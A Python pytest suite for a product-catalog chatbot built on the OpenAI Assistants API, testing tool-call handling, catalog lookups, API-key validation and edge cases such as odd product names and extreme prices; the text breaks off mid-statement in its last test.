import pytest
import json
import os
import time
import threading
import psutil
import queue
from unittest.mock import patch, MagicMock, call
import sys
from datetime import datetime
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from app import EventHandler, init_client, load_catalog, RateLimitExceeded
import openai
import gc
import re

# Test data
@pytest.fixture
def sample_catalog():
    return [
        {
            "PRODUCT_ID": 1,
            "Name": "Apple MacBook Pro",
            "Description": "16-inch, 16GB RAM, 1TB SSD",
            "Price": 2399,
            "Stock_availability": 15
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Samsung Galaxy S21",
            "Description": "6.2-inch, 8GB RAM, 128GB Storage",
            "Price": 799,
            "Stock_availability": 30
        }
    ]

@pytest.fixture
def event_handler():
    """Fixture to create an EventHandler instance in test mode"""
    handler = EventHandler(test_mode=True)
    handler.client = MagicMock()
    handler.client.beta = MagicMock()
    handler.client.beta.threads = MagicMock()
    handler.client.beta.threads.runs = MagicMock()
    return handler

@pytest.fixture
def mock_openai_client():
    """Fixture for mocked OpenAI client with common configurations"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    return mock_client

@pytest.fixture
def mock_stream():
    """Fixture for mocked stream with common configurations"""
    mock_stream = MagicMock()
    mock_stream.text_deltas = ["delta1", "delta2"]
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)
    return mock_stream

@pytest.fixture
def mock_tool_call():
    """Fixture for mocked tool call with common configurations"""
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = json.dumps({"Name": "test"})
    return mock_tool

@pytest.fixture
def mock_data(mock_tool_call):
    """Fixture for mocked data with common configurations"""
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool_call]
    return mock_data

@pytest.fixture
def test_catalog():
    return [
        {
            "PRODUCT_ID": 1,
            "Name": "Laptop",
            "Description": "High-performance laptop",
            "Price": 999.99,
            "Stock_availability": 10
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Smartphone",
            "Description": "Latest smartphone model",
            "Price": 599.99,
            "Stock_availability": 0
        }
    ]

@pytest.fixture
def handler():
    """Create a test event handler"""
    return EventHandler(test_mode=True)

# Test initialization functions
def test_init_client_missing_key():
    """Test initialization of OpenAI client with missing API key"""
    with patch.dict(os.environ, {}, clear=True):
        with pytest.raises(ValueError) as exc_info:
            init_client()
        assert "OPENAI_API_KEY environment variable is not set" in str(exc_info.value)

def test_load_catalog_missing_file():
    """Test loading catalog with missing file"""
    with patch('builtins.open', side_effect=FileNotFoundError):
        with pytest.raises(FileNotFoundError) as exc_info:
            load_catalog()
        assert "catalog.json file not found" in str(exc_info.value)

def test_load_catalog_invalid_json():
    """Test loading catalog with invalid JSON"""
    mock_open = MagicMock()
    mock_open.return_value.__enter__.return_value.read.return_value = "invalid json"
    with patch('builtins.open', mock_open):
        with pytest.raises(ValueError) as exc_info:
            load_catalog()
        assert "Invalid JSON format in catalog.json" in str(exc_info.value)

# Test event handling methods
def test_on_text_created(event_handler, capsys):
    """Test text creation event handler"""
    event_handler.test_mode = False  # Temporarily disable test mode to check output
    event_handler.on_text_created("test message")
    captured = capsys.readouterr()
    assert "assistant > " in captured.out
    event_handler.test_mode = True  # Re-enable test mode

def test_on_text_delta(event_handler, capsys):
    """Test text delta event handler"""
    event_handler.test_mode = False  # Temporarily disable test mode to check output
    mock_delta = MagicMock()
    mock_delta.value = "test delta"
    event_handler.on_text_delta(mock_delta, None)
    captured = capsys.readouterr()
    assert "test delta" in captured.out
    event_handler.test_mode = True  # Re-enable test mode

def test_on_tool_call_created(event_handler, capsys):
    """Test tool call creation event handler"""
    event_handler.test_mode = False  # Temporarily disable test mode to check output
    event_handler.on_tool_call_created(None)
    captured = capsys.readouterr()
    assert "i'm searching..." in captured.out
    event_handler.test_mode = True  # Re-enable test mode

def test_on_tool_call_delta_with_input(event_handler, capsys):
    """Test tool call delta event handler with input"""
    event_handler.test_mode = False  # Temporarily disable test mode to check output
    mock_delta = MagicMock()
    mock_delta.type = "code_interpreter"
    mock_delta.code_interpreter.input = "test input"
    mock_delta.code_interpreter.outputs = None
    event_handler.on_tool_call_delta(mock_delta, None)
    captured = capsys.readouterr()
    assert "test input" in captured.out
    event_handler.test_mode = True  # Re-enable test mode

def test_on_tool_call_delta_with_output(event_handler, capsys):
    """Test tool call delta event handler with output"""
    event_handler.test_mode = False  # Temporarily disable test mode to check output
    mock_delta = MagicMock()
    mock_delta.type = "code_interpreter"
    mock_delta.code_interpreter.input = None
    mock_output = MagicMock()
    mock_output.type = "logs"
    mock_output.logs = "test output"
    mock_delta.code_interpreter.outputs = [mock_output]
    event_handler.on_tool_call_delta(mock_delta, None)
    captured = capsys.readouterr()
    assert "test output" in captured.out
    event_handler.test_mode = True  # Re-enable test mode

def test_on_tool_call_created_with_error(event_handler, capsys):
    """Test tool call creation event handler with error"""
    event_handler.test_mode = False  # Temporarily disable test mode to check output
    event_handler.on_tool_call_created(None)
    captured = capsys.readouterr()
    assert "i'm searching..." in captured.out
    event_handler.test_mode = True  # Re-enable test mode

def test_on_tool_call_created_with_none_tool():
    """Test on_tool_call_created with None tool"""
    handler = EventHandler(test_mode=True)
    handler.on_tool_call_created(None)
    # Should not raise any exception

# Test Catalog Loading
def test_catalog_loading():
    """Test that the catalog.json file loads correctly and has the expected structure"""
    with open("catalog.json") as file:
        catalog = json.load(file)
    
    assert isinstance(catalog, list), "Catalog should be a list"
    assert len(catalog) > 0, "Catalog should not be empty"
    
    # Check structure of first item
    first_item = catalog[0]
    required_fields = ["PRODUCT_ID", "Name", "Description", "Price", "Stock_availability"]
    for field in required_fields:
        assert field in first_item, f"Field {field} missing from catalog item"

# Test get_product_info function
def test_get_product_info_existing_product(event_handler, sample_catalog):
    """Test getting information for an existing product"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_product_info("Apple MacBook Pro")
        expected_output = "The product is Apple MacBook Pro with description: 16-inch, 16GB RAM, 1TB SSD and price: 2399."
        assert result == expected_output

def test_get_product_info_nonexistent_product(event_handler, sample_catalog):
    """Test getting information for a non-existent product"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_product_info("NonExistentProduct")
        assert result == "Product not found."

def test_get_product_info_with_none_name():
    """Test get_product_info with None name"""
    handler = EventHandler(test_mode=True)
    with pytest.raises(ValueError) as exc_info:
        handler.get_product_info(None)
    assert "Product name cannot be None" in str(exc_info.value)

# Test get_product_stock function
def test_get_product_stock_existing_product(event_handler, sample_catalog):
    """Test getting stock for an existing product"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_product_stock("Samsung Galaxy S21")
        expected_output = "The product Samsung Galaxy S21 is in stock with availability: 30."
        assert result == expected_output

def test_get_product_stock_nonexistent_product(event_handler, sample_catalog):
    """Test getting stock for a non-existent product"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_product_stock("NonExistentProduct")
        assert result == "Product not found."

def test_get_product_stock_with_none_name():
    """Test get_product_stock with None name"""
    handler = EventHandler(test_mode=True)
    with pytest.raises(ValueError) as exc_info:
        handler.get_product_stock(None)
    assert "Product name cannot be None" in str(exc_info.value)

# Test get_all_products function
def test_get_all_products(event_handler, sample_catalog):
    """Test getting all products"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_all_products()
        expected_products = ["Apple MacBook Pro", "Samsung Galaxy S21"]
        assert all(product in result for product in expected_products)

# Test error handling
def test_empty_catalog_handling(event_handler):
    """Test handling of empty catalog"""
    with patch('app.catalog', []):
        result = event_handler.get_all_products()
        assert result == "The available products are: ."

def test_special_characters_handling(event_handler, sample_catalog):
    """Test handling of special characters in product names"""
    with patch('app.catalog', sample_catalog):
        tool_call = MagicMock()
        tool_call.id = "test_id"
        tool_call.function.name = "get_product_info"
        tool_call.function.arguments = json.dumps({"Name": "!@#$%^&*()"})
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = [tool_call]
        
        event_handler.handle_requires_action(data, "run_id")
        
        assert any(output["tool_call_id"] == "test_id" and "Product not found." in output["output"] 
                  for output in event_handler.tool_outputs)

# Test direct method calls
def test_direct_get_product_info(event_handler, sample_catalog):
    """Test direct call to get_product_info method"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_product_info("Apple MacBook Pro")
        assert "The product is Apple MacBook Pro" in result
        assert "16-inch, 16GB RAM, 1TB SSD" in result
        assert "2399" in result

def test_direct_get_product_stock(event_handler, sample_catalog):
    """Test direct call to get_product_stock method"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_product_stock("Samsung Galaxy S21")
        assert "The product Samsung Galaxy S21 is in stock with availability: 30" in result

def test_direct_get_all_products(event_handler, sample_catalog):
    """Test direct call to get_all_products method"""
    with patch('app.catalog', sample_catalog):
        result = event_handler.get_all_products()
        assert "Apple MacBook Pro" in result
        assert "Samsung Galaxy S21" in result

# New edge case tests
def test_product_name_case_insensitivity(event_handler, sample_catalog):
    """Test that product search is case-insensitive"""
    with patch('app.catalog', sample_catalog):
        variations = [
            "apple macbook pro",
            "APPLE MACBOOK PRO",
            "Apple MacBook Pro",
            "aPpLe mAcBoOk PrO"
        ]
        for name in variations:
            result = event_handler.get_product_info(name)
            assert "The product is Apple MacBook Pro" in result

def test_product_name_with_whitespace(event_handler, sample_catalog):
    """Test handling of product names with extra whitespace"""
    with patch('app.catalog', sample_catalog):
        variations = [
            "  Apple MacBook Pro  ",
            "Apple MacBook Pro   ",
            "   Apple MacBook Pro",
            "\tApple MacBook Pro\n"
        ]
        for name in variations:
            result = event_handler.get_product_info(name)
            assert "The product is Apple MacBook Pro" in result

def test_product_name_unicode_characters(event_handler, sample_catalog):
    """Test handling of product names with unicode characters"""
    with patch('app.catalog', sample_catalog):
        # Test with various Unicode characters
        special_names = [
            "Apple MacBook Pro™",
            "Apple MacBook Pro®",
            "Apple MacBook Pro°",
            "Apple MacBook Pro–Pro",
            "Apple MacBook Pro…"
        ]
        for name in special_names:
            result = event_handler.get_product_info(name)
            assert "Product not found." in result

def test_multiple_tool_calls_in_single_request(event_handler, sample_catalog):
    """Test handling multiple tool calls in a single request"""
    with patch('app.catalog', sample_catalog):
        # Create mock functions with proper name attribute
        mock_info_func = MagicMock()
        mock_info_func.name = "get_product_info"
        mock_info_func.arguments = json.dumps({"Name": "Apple MacBook Pro"})
        
        mock_stock_func = MagicMock()
        mock_stock_func.name = "get_product_stock"
        mock_stock_func.arguments = json.dumps({"Name": "Apple MacBook Pro"})
        
        mock_all_func = MagicMock()
        mock_all_func.name = "get_all_products"
        mock_all_func.arguments = json.dumps({"Name": ""})
        
        # Create tool calls with proper function mocks
        tool_calls = [
            MagicMock(id="1", function=mock_info_func),
            MagicMock(id="2", function=mock_stock_func),
            MagicMock(id="3", function=mock_all_func)
        ]
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = tool_calls
        
        event_handler.handle_requires_action(data, "run_id")
        
        assert len(event_handler.tool_outputs) == 3
        assert any("The product is Apple MacBook Pro" in output["output"] 
                  for output in event_handler.tool_outputs)
        assert any("is in stock with availability" in output["output"] 
                  for output in event_handler.tool_outputs)
        assert any("The available products are" in output["output"] 
                  for output in event_handler.tool_outputs)

def test_invalid_tool_name(event_handler, sample_catalog):
    """Test handling of invalid tool names"""
    with patch('app.catalog', sample_catalog):
        tool_call = MagicMock()
        tool_call.id = "test_id"
        tool_call.function.name = "invalid_tool_name"
        tool_call.function.arguments = json.dumps({"Name": "Apple MacBook Pro"})
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = [tool_call]
        
        event_handler.handle_requires_action(data, "run_id")
        assert len(event_handler.tool_outputs) == 0

def test_malformed_json_arguments(event_handler, sample_catalog):
    """Test handling of malformed JSON in tool arguments"""
    with patch('app.catalog', sample_catalog):
        tool_call = MagicMock()
        tool_call.id = "test_id"
        tool_call.function.name = "get_product_info"
        tool_call.function.arguments = "invalid json"
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = [tool_call]
        
        with pytest.raises(json.JSONDecodeError):
            event_handler.handle_requires_action(data, "run_123")

def test_missing_name_argument(event_handler, sample_catalog):
    """Test handling of missing Name argument in tool calls"""
    with patch('app.catalog', sample_catalog):
        mock_func = MagicMock()
        mock_func.name = "get_product_info"
        
        tool_call = MagicMock()
        tool_call.id = "test_id"
        tool_call.function = mock_func
        tool_call.function.arguments = json.dumps({})  # Missing Name argument
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = [tool_call]
        
        event_handler.handle_requires_action(data, "run_123")
        assert len(event_handler.tool_outputs) == 1
        assert "Product not found." in event_handler.tool_outputs[0]["output"]

def test_empty_name_argument(event_handler, sample_catalog):
    """Test handling of empty Name argument"""
    with patch('app.catalog', sample_catalog):
        tool_call = MagicMock()
        tool_call.id = "test_id"
        tool_call.function.name = "get_product_info"
        tool_call.function.arguments = json.dumps({"Name": ""})
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = [tool_call]
        
        event_handler.handle_requires_action(data, "run_123")
        assert any("Product not found." in output["output"] 
                  for output in event_handler.tool_outputs)

def test_very_long_product_name(event_handler, sample_catalog):
    """Test handling of very long product names"""
    with patch('app.catalog', sample_catalog):
        very_long_name = "A" * 1000  # 1000 character product name
        result = event_handler.get_product_info(very_long_name)
        assert "Product not found." in result

def test_null_product_name(event_handler, sample_catalog):
    """Test handling of None as product name"""
    with patch('app.catalog', sample_catalog):
        with pytest.raises(ValueError) as exc_info:
            event_handler.get_product_info(None)
        assert "Product name cannot be None" in str(exc_info.value)

def test_numeric_product_name(event_handler, sample_catalog):
    """Test handling of numeric product names"""
    with patch('app.catalog', sample_catalog):
        numeric_names = [
            "123",
            "0",
            "-1",
            "3.14",
            "1e6"
        ]
        for name in numeric_names:
            result = event_handler.get_product_info(name)
            assert "Product not found." in result

# Additional edge cases for product names
def test_partial_product_name_match(event_handler, sample_catalog):
    """Test that partial product names don't match"""
    with patch('app.catalog', sample_catalog):
        partial_names = [
            "Apple",
            "MacBook",
            "Pro",
            "Samsung",
            "Galaxy",
            "S21"
        ]
        for name in partial_names:
            result = event_handler.get_product_info(name)
            assert "Product not found." in result

def test_similar_product_names(event_handler):
    """Test handling of similar product names"""
    similar_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "Apple MacBook Pro",
            "Description": "16-inch model",
            "Price": 2399,
            "Stock_availability": 15
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Apple MacBook Pro M1",
            "Description": "13-inch model",
            "Price": 1299,
            "Stock_availability": 10
        },
        {
            "PRODUCT_ID": 3,
            "Name": "Apple MacBook Pro Max",
            "Description": "14-inch model",
            "Price": 1999,
            "Stock_availability": 5
        }
    ]
    
    with patch('app.catalog', similar_products):
        # Test exact matches work correctly
        result = event_handler.get_product_info("Apple MacBook Pro")
        assert "16-inch model" in result
        
        result = event_handler.get_product_info("Apple MacBook Pro M1")
        assert "13-inch model" in result

def test_product_name_with_special_characters(event_handler):
    """Test handling of product names with special characters"""
    special_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "Product & More",
            "Description": "Test product",
            "Price": 99,
            "Stock_availability": 5
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Product (2023)",
            "Description": "New version",
            "Price": 199,
            "Stock_availability": 10
        },
        {
            "PRODUCT_ID": 3,
            "Name": "Product/Item",
            "Description": "Combo product",
            "Price": 299,
            "Stock_availability": 15
        }
    ]
    
    with patch('app.catalog', special_products):
        for product in special_products:
            result = event_handler.get_product_info(product["Name"])
            assert product["Description"] in result

def test_price_boundary_conditions(event_handler):
    """Test handling of extreme price values"""
    price_test_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "Free Product",
            "Description": "Zero price product",
            "Price": 0,
            "Stock_availability": 1
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Expensive Product",
            "Description": "High price product",
            "Price": 999999999,
            "Stock_availability": 1
        },
        {
            "PRODUCT_ID": 3,
            "Name": "Negative Price Product",
            "Description": "Invalid price product",
            "Price": -100,
            "Stock_availability": 1
        }
    ]
    
    with patch('app.catalog', price_test_products):
        result = event_handler.get_product_info("Free Product")
        assert "price: 0" in result
        
        result = event_handler.get_product_info("Expensive Product")
        assert "price: 999999999" in result
        
        result = event_handler.get_product_info("Negative Price Product")
        assert "price: -100" in result

def test_stock_boundary_conditions(event_handler):
    """Test handling of extreme stock values"""
    stock_test_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "Out of Stock",
            "Description": "No stock product",
            "Price": 99,
            "Stock_availability": 0
        },
        {
            "PRODUCT_ID": 2,
            "Name": "High Stock",
            "Description": "Lots in stock",
            "Price": 99,
            "Stock_availability": 999999999
        },
        {
            "PRODUCT_ID": 3,
            "Name": "Negative Stock",
            "Description": "Invalid stock",
            "Price": 99,
            "Stock_availability": -1
        }
    ]
    
    with patch('app.catalog', stock_test_products):
        result = event_handler.get_product_stock("Out of Stock")
        assert "availability: 0" in result
        
        result = event_handler.get_product_stock("High Stock")
        assert "availability: 999999999" in result
        
        result = event_handler.get_product_stock("Negative Stock")
        assert "availability: -1" in result

def test_duplicate_product_names(event_handler):
    """Test handling of duplicate product names"""
    duplicate_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "Same Product",
            "Description": "First version",
            "Price": 99,
            "Stock_availability": 5
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Same Product",
            "Description": "Second version",
            "Price": 199,
            "Stock_availability": 10
        }
    ]
    
    with patch('app.catalog', duplicate_products):
        result = event_handler.get_product_info("Same Product")
        # Should return the first matching product
        assert "First version" in result
        assert "price: 99" in result

def test_mixed_case_product_search(event_handler):
    """Test searching with mixed case in different parts of the name"""
    test_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "MacBook PRO",
            "Description": "Test product",
            "Price": 999,
            "Stock_availability": 5
        }
    ]
    
    with patch('app.catalog', test_products):
        variations = [
            "MACBOOK pro",
            "macbook PRO",
            "MacBook pro",
            "macbook pro",
            "MACBOOK PRO",
            "MacBook PRO"
        ]
        for variation in variations:
            result = event_handler.get_product_info(variation)
            assert "Product not found." not in result
            assert "Test product" in result

def test_concurrent_tool_calls(event_handler, sample_catalog):
    """Test handling multiple concurrent tool calls with same product"""
    with patch('app.catalog', sample_catalog):
        # Create multiple tool calls for the same product
        tool_calls = []
        for i in range(5):  # Create 5 identical calls
            mock_func = MagicMock()
            mock_func.name = "get_product_info"
            mock_func.arguments = json.dumps({"Name": "Apple MacBook Pro"})
            tool_calls.append(MagicMock(id=f"test_id_{i}", function=mock_func))
        
        data = MagicMock()
        data.required_action.submit_tool_outputs.tool_calls = tool_calls
        
        event_handler.handle_requires_action(data, "run_id")
        
        assert len(event_handler.tool_outputs) == 5
        for output in event_handler.tool_outputs:
            assert "The product is Apple MacBook Pro" in output["output"]

def test_empty_description_and_missing_fields(event_handler):
    """Test handling of products with empty descriptions or missing fields"""
    incomplete_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "Empty Description",
            "Description": "",
            "Price": 99,
            "Stock_availability": 5
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Missing Price",
            "Description": "No price set",
            "Stock_availability": 5
        },
        {
            "PRODUCT_ID": 3,
            "Name": "Missing Stock",
            "Description": "No stock info",
            "Price": 99
        }
    ]
    
    with patch('app.catalog', incomplete_products):
        result = event_handler.get_product_info("Empty Description")
        assert "description: " in result
        
        result = event_handler.get_product_info("Missing Price")
        assert "Missing Price" in result  # Should still find the product
        
        result = event_handler.get_product_stock("Missing Stock")
        assert "Missing Stock" in result  # Should still find the product

# Test initialization and error handling
def test_init_client_with_invalid_key():
    """Test initialization with invalid API key"""
    with patch.dict(os.environ, {"OPENAI_API_KEY": "invalid_key"}):
        with pytest.raises(ValueError, match="Invalid API key format: must start with 'sk-'"):
            init_client()

def test_event_handler_initialization():
    """Test EventHandler initialization"""
    handler = EventHandler(test_mode=True)  # Set test mode to True
    assert handler.tool_outputs == []
    assert handler.test_mode == True  # Check test mode is True
    assert handler.client is not None  # Verify client is initialized

def test_event_handler_test_mode():
    """Test EventHandler test mode property"""
    handler = EventHandler(test_mode=True)  # Initialize with test mode
    assert handler.test_mode == True
    handler.test_mode = False
    assert handler.test_mode == False
    handler.test_mode = True
    assert handler.test_mode == True

# Test event handling
def test_on_event_non_action_event(event_handler):
    """Test handling of non-action events"""
    mock_event = MagicMock()
    mock_event.event = "thread.run.completed"
    event_handler.on_event(mock_event)
    assert len(event_handler.tool_outputs) == 0

def test_handle_requires_action_with_invalid_tool(event_handler):
    """Test handling of invalid tool in required action"""
    mock_tool = MagicMock()
    mock_tool.function = MagicMock()
    mock_tool.function.name = "invalid_tool"
    mock_tool.function.arguments = json.dumps({"Name": "test"})
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    event_handler.handle_requires_action(mock_data, "test_run_id")
    assert len(event_handler.tool_outputs) == 0

def test_submit_tool_outputs_in_test_mode(event_handler):
    """Test submit_tool_outputs behavior in test mode"""
    event_handler.test_mode = True
    event_handler.submit_tool_outputs([], "test_run_id")
    # Should not raise any exceptions

def test_on_tool_call_delta_with_different_types(event_handler, capsys):
    """Test on_tool_call_delta with different output types"""
    mock_delta = MagicMock()
    mock_delta.type = "code_interpreter"
    
    # Test with input
    mock_delta.code_interpreter.input = "test input"
    mock_delta.code_interpreter.outputs = None
    event_handler.on_tool_call_delta(mock_delta, None)
    captured = capsys.readouterr()
    assert "test input" in captured.out
    
    # Test with output logs
    mock_delta.code_interpreter.input = None
    mock_output = MagicMock()
    mock_output.type = "logs"
    mock_output.logs = "test output"
    mock_delta.code_interpreter.outputs = [mock_output]
    event_handler.on_tool_call_delta(mock_delta, None)
    captured = capsys.readouterr()
    assert "test output" in captured.out

def test_handle_requires_action_with_missing_function_name(event_handler):
    """Test handling of tool calls without function name"""
    mock_tool = MagicMock()
    mock_tool.function = MagicMock()
    delattr(mock_tool.function, 'name')  # Remove name attribute
    mock_tool.function.arguments = json.dumps({"Name": "test"})
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    event_handler.handle_requires_action(mock_data, "test_run_id")
    assert len(event_handler.tool_outputs) == 0

def test_get_product_info_with_type_conversion(event_handler, sample_catalog):
    """Test get_product_info with various input types requiring conversion"""
    with patch('app.catalog', sample_catalog):
        # Test with integer input
        result = event_handler.get_product_info(1)
        assert "Product not found." in result
        
        # Test with float input
        result = event_handler.get_product_info(1.5)
        assert "Product not found." in result
        
        # Test with boolean input
        result = event_handler.get_product_info(True)
        assert "Product not found." in result

def test_get_product_stock_with_type_conversion(event_handler, sample_catalog):
    """Test get_product_stock with various input types requiring conversion"""
    with patch('app.catalog', sample_catalog):
        # Test with integer input
        result = event_handler.get_product_stock(1)
        assert "Product not found." in result
        
        # Test with float input
        result = event_handler.get_product_stock(1.5)
        assert "Product not found." in result
        
        # Test with boolean input
        result = event_handler.get_product_stock(True)
        assert "Product not found." in result

def test_get_all_products_with_empty_catalog(event_handler):
    """Test get_all_products with empty catalog"""
    with patch('app.catalog', []):
        result = event_handler.get_all_products()
        assert result == "The available products are: ."

def test_handle_requires_action_with_invalid_json(event_handler):
    """Test handling of invalid JSON in tool arguments"""
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = "invalid json"
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    with pytest.raises(json.JSONDecodeError):
        event_handler.handle_requires_action(mock_data, "test_run_id")

def test_submit_tool_outputs_with_stream(event_handler):
    """Test submit_tool_outputs with stream handling"""
    mock_stream = MagicMock()
    mock_stream.text_deltas = ["delta1", "delta2"]
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    event_handler.test_mode = False
    event_handler.current_run = MagicMock()
    event_handler.current_run.thread_id = "thread_123"
    event_handler.current_run.id = "run_123"
    event_handler.client.beta.threads.runs.submit_tool_outputs_stream.return_value = mock_stream

    event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
    event_handler.client.beta.threads.runs.submit_tool_outputs_stream.assert_called_once()

def test_get_product_info_with_none_catalog():
    """Test get_product_info with None catalog"""
    handler = EventHandler(test_mode=True)
    with patch('app.catalog', None):
        with pytest.raises(TypeError) as exc_info:
            handler.get_product_info("test")
        assert "Product catalog is not initialized" in str(exc_info.value)

def test_get_product_stock_with_none_catalog():
    """Test get_product_stock with None catalog"""
    handler = EventHandler(test_mode=True)
    with patch('app.catalog', None):
        with pytest.raises(TypeError) as exc_info:
            handler.get_product_stock("test")
        assert "Product catalog is not initialized" in str(exc_info.value)

def test_handle_requires_action_with_invalid_tool_name():
    """Test handle_requires_action with invalid tool name"""
    handler = EventHandler(test_mode=True)
    mock_tool = MagicMock()
    mock_tool.id = "test_id"
    mock_tool.function = MagicMock()
    mock_tool.function.name = "invalid_tool"
    mock_tool.function.arguments = "{}"
    
    mock_data = MagicMock()
    mock_data.required_action = MagicMock()
    mock_data.required_action.submit_tool_outputs = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 0  # Invalid tool should be ignored

def test_handle_requires_action_with_missing_name():
    """Test handle_requires_action with missing Name argument"""
    handler = EventHandler()
    handler.test_mode = True  # Enable test mode to avoid API calls
    mock_tool = MagicMock()
    mock_tool.function = MagicMock()
    mock_tool.function.name = "get_product_info"
    mock_tool.function.arguments = json.dumps({})  # Missing Name argument
    mock_tool.id = "test_id"
    
    mock_data = MagicMock()
    mock_data.required_action.submit_tool_outputs.tool_calls = [mock_tool]
    
    handler.handle_requires_action(mock_data, "run_123")
    assert len(handler.tool_outputs) == 1
    assert "Product not found." in handler.tool_outputs[0]["output"]

def test_submit_tool_outputs_without_current_run():
    """Test submit_tool_outputs without current_run attribute"""
    handler = EventHandler(test_mode=True)
    handler.submit_tool_outputs([], "run_123")
    # Should not raise any exception

def test_submit_tool_outputs_with_current_run():
    """Test submit_tool_outputs with current_run attribute"""
    handler = EventHandler(test_mode=True)
    handler.test_mode = False  # Explicitly set to false to test non-test mode behavior
    handler.current_run = MagicMock()
    handler.current_run.thread_id = "thread_123"
    handler.current_run.id = "run_123"
    handler.client = MagicMock()  # Add mock client
    handler.client.beta = MagicMock()
    handler.client.beta.threads = MagicMock()
    handler.client.beta.threads.runs = MagicMock()

    mock_stream = MagicMock()
    mock_stream.text_deltas = ["delta1", "delta2"]
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    handler.client.beta.threads.runs.submit_tool_outputs_stream.return_value = mock_stream
    handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
    handler.client.beta.threads.runs.submit_tool_outputs_stream.assert_called_once()

def test_main_block_with_stream_error():
    """Test main block with stream error"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.side_effect = Exception("Stream error")

    mock_openai = MagicMock()
    mock_openai.return_value = mock_client

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('builtins.print') as mock_print:

        # Import app module
        import importlib
        import app
        importlib.reload(app)

        # Run main block
        try:
            app.run_main_block()
        except SystemExit:
            pass  # Expected exit

        # Verify error messages were printed
        mock_print.assert_any_call("Error during initialization: Stream error")
        mock_print.assert_any_call("Error: Application not properly initialized")

def test_main_block_with_message_creation_error():
    """Test main block with message creation error"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.messages.create.side_effect = Exception("Message creation error")

    mock_openai = MagicMock()
    mock_openai.return_value = mock_client

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
